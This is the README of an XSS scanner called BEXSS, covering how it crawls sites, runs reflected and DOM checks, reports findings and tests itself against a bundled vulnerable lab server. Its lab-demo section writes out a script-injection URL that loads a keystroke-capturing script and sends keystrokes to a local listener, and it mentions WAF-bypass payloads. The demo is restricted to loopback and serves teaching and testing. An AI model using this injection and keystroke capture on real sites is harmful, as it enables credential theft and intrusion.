# BEXSS

[![tests](https://github.com/harshilnayi/BEXSS/actions/workflows/tests.yml/badge.svg)](https://github.com/harshilnayi/BEXSS/actions/workflows/tests.yml)

BEXSS is a small XSS scanner in Python with a Tkinter GUI. It crawls a site,
fuzzes URL parameters and POST form fields for reflected XSS, loads URLs in
headless Chrome to check for DOM XSS, and writes PDF, CSV and HTML reports.

## What it tests

**Crawl.** Starting from the URL you enter, the crawler follows `<a href>` links on the same
host and port, to the depth you set (1 to 5, default 2). It keeps every fetched URL that has a
query string and every form with `method="post"` and at least one named `input` or `textarea`.
A form whose `action` points to another host or port is skipped, so that no payload is posted
to a site you did not enter. "Same host and port" compares the `host:port` part of the URL as
it is written: `http://` and `https://` under one name count as the same site.
The URL you entered is always scanned too.

**Reflected check** (`requests`, 8 threads). For each URL, every query parameter in turn is
replaced with each payload; a `FUZZ` marker anywhere in the URL is replaced as well. For each
POST form, every field in turn gets each payload while the other fields keep their defaults.
A redirect is followed only while it stays on the host and port of the request; one that
points elsewhere is not followed, and the redirect response itself is what gets checked.
A finding is recorded when both are true:

- the payload comes back unchanged in the response body, and
- the response `Content-Type` is `text/html` or `application/xhtml+xml`, or is missing.

Every payload contains `<`, so a page that HTML-escapes its output does not match. Responses
of every other content type are skipped. That leaves out JSON and plain text, and it also
leaves out `image/svg+xml` and `text/xml`, where a browser can run script, so a reflection in
an SVG or XML response is missed. A finding shows that the server returns markup unescaped in
an HTML response. It does not show that the markup runs: the check does not look at where the
payload lands (a comment, a `<textarea>`, a script string) and does not know about a Content
Security Policy. Treat a reflected finding as a candidate to confirm in a browser.

**DOM pass** (Selenium, headless Chrome). Each URL is loaded with a payload that sets
`window.__domxss = 1`, once as `<svg><script>` and once as `<img onerror>`. After one second
the scanner reads the flag. A finding is recorded only when the flag is set, which means the
injected script ran in the browser; a screenshot is saved with it. The browser goes to
`about:blank` before each load, so the flag cannot be left over from the page before. The
payload goes where the `FUZZ` marker is. A URL without a marker gets the payload, URL-encoded,
appended as the name of an extra query parameter with an empty value (`...&<payload>=`). That
reaches only code that works on the whole query string, the whole URL or the parameter names,
so to test a specific parameter in this pass enter the URL as `...?q=FUZZ`. The pass does not
tell a client-side sink from a server-side reflection: both run the script, and both are
reported as "DOM".

Each check stops at its first finding for a URL or form and moves on, so there is at most one
finding per URL or form per check, not one per parameter or field. A URL can have both a
Reflective and a DOM finding. Reports name the two checks "Reflective" and "DOM".
The severity column is a fixed label per check (Reflective: High, DOM: Moderate), not a risk
rating.

Payloads are in `xss_payloads.py`: four by default, and three more spellings (backtick calls,
a base64 `iframe srcdoc`) with the "Include WAF-bypass payloads" checkbox.

## What it does not do

- No stored XSS detection. It only looks at the response to the request that carried the payload.
- No WAF detection or fingerprinting. The extra payloads are sent blindly.
- No login, and no way to supply cookies or headers. It scans what an anonymous visitor sees.
- No GET forms, no `select` fields, no URL fragments (`#...`), no links created by JavaScript.
  The DOM pass covers URLs only, not forms.
- No template injection checks and no out-of-band (blind) XSS callbacks.
- The limit to one host and port has two gaps. The crawler's own page fetches, which carry no
  payload, follow redirects to any host. In the DOM pass Chrome follows a redirect wherever
  it points, and the payload goes along when the target copies it into the redirect.
- No rate limiting and no retries. A scan request that fails is written to the log and ends
  the work on that URL. A page the crawler cannot fetch is skipped without a message.
- No command line. The GUI is the only entry point.

## Install and run

Tested with Python 3.12 and the versions pinned in `requirements.txt`. Tkinter must be
available (on Debian or Ubuntu: `sudo apt install python3-tk`). The DOM pass needs Google
Chrome and a matching `chromedriver`. Selenium uses the ones on your system and tries to
download what is missing (Selenium Manager). If the browser cannot be started, the DOM pass
logs an error and the rest of the scan still completes.

```bash
git clone https://github.com/harshilnayi/BEXSS.git
cd BEXSS
python -m venv venv && source venv/bin/activate    # Windows: venv\Scripts\activate
pip install -r requirements.txt
python gui_launcher.py
```

Enter a full `http://` or `https://` URL, set the crawl depth and press "Start Crawl & Scan".
Output goes to the directory you started it from. A scan stopped with "Stop Scan" writes no
reports.

| File | Content |
| --- | --- |
| `scan_report.pdf` | Summary table. Long URLs are cut to fit. |
| `scan_report.csv`, `scan_report.html` | Full URL, field, response headers and cookies per finding. Written only when there is a finding. |
| `scan_log.txt` | One JSON line per finding. |
| `screenshots/` | One PNG per DOM finding. |

These files contain the target's response headers and cookies. Handle them as you would any
other test evidence.

TLS certificates are verified. "Skip TLS certificate verification" turns that off for one
scan, for lab hosts with self-signed certificates, and the log says so.

## Lab demo

`tests/lab_server.py` is a deliberately vulnerable site for trying the tool. It uses only the
standard library and listens on 127.0.0.1.

```bash
python tests/lab_server.py 8000
```

Scan `http://127.0.0.1:8000` and the reflected check reports three findings: the `q`
parameter of `/search`, the `message` field of the `/comment` form, and `/dom/comment`. The
last one reflects the payload inside an HTML comment, where it does not run; it is there to
show the limit of the reflected check. To see the DOM pass, scan
`http://127.0.0.1:8000/dom/write?q=FUZZ` or `http://127.0.0.1:8000/dom/inner?q=FUZZ`.

**Keystroke demo.** This shows what an injected script can do once it runs. Start the two
helper servers, from two terminals or with the "Lab demo" buttons in the GUI:

```bash
python demo_payload_server.py    # serves keystroke_demo.js on 127.0.0.1:8080
python callback_listener.py      # prints what it receives on 127.0.0.1:9000
```

Then open this URL in a browser on the same machine and type on the page:

```
http://127.0.0.1:8000/search?q=%3Cscript+src%3D%22http%3A%2F%2F127.0.0.1%3A8080%2Fkeystroke_demo.js%22%3E%3C%2Fscript%3E
```

The listener prints a `[+] Keystroke: ...` line for each character key. Limits, all on
purpose:

- Both servers listen on 127.0.0.1 only, on fixed ports 8080 and 9000.
- `keystroke_demo.js` does nothing unless the page hostname is `localhost`, `127.0.0.1` or
  `[::1]`, and it only ever calls 127.0.0.1.
- The listener answers 403 to a client that is not on the loopback interface.
- The scanner never sends this script as a payload.

The listener is one Flask route that prints a query parameter. It is not a command and
control server and keeps no state.

## Tests

```bash
pip install -r requirements-dev.txt
pytest
```

The tests start `tests/lab_server.py` on a free 127.0.0.1 port and run the crawler and scanner
against it. The scanner is never pointed at any other host. The scope tests start a second
server on another 127.0.0.1 port, which stands in for a site that is not the target, and
check that no request reaches it.

- Default run: reflected parameter found, escaped reflection not flagged, JSON and plain-text
  responses not flagged, crawled links with query strings and POST form fields scanned, a
  form or redirect that leaves the host not followed, a malformed link not stopping the
  crawl, reports written, worker errors logged, TLS verification on by default, demo servers
  loopback only.
- `dom` tests: the DOM pass and the keystroke demo in headless Chrome. They are skipped when
  `chromedriver` is not on `PATH`.
- `gui` tests: scans started from the real window, and a crawl error shown in its log. They
  run only with `BEXSS_GUI_TESTS=1`.

The GitHub Actions workflow runs `flake8` and all three groups on Ubuntu with Python 3.12,
the `gui` group under Xvfb.

## Responsible use

Test only systems you own or have written permission to test. Scanning sends attack payloads
to every parameter and form the crawler collects on the target, and submits POST forms with
test data, which can create records there. Doing that to a system without authorisation can be a
criminal offence. Use the lab server in this repository to learn how the tool behaves before
pointing it at anything else.

## Authors

Built in July 2025 by [Harshil Nayi](https://github.com/harshilnayi) and Shanay.

## Licence

MIT, see [LICENSE](LICENSE). The bundled DejaVu fonts (`DejaVuSans.ttf`,
`DejaVuSans-Bold.ttf`) are distributed under their own
[licence](https://dejavu-fonts.github.io/License.html).
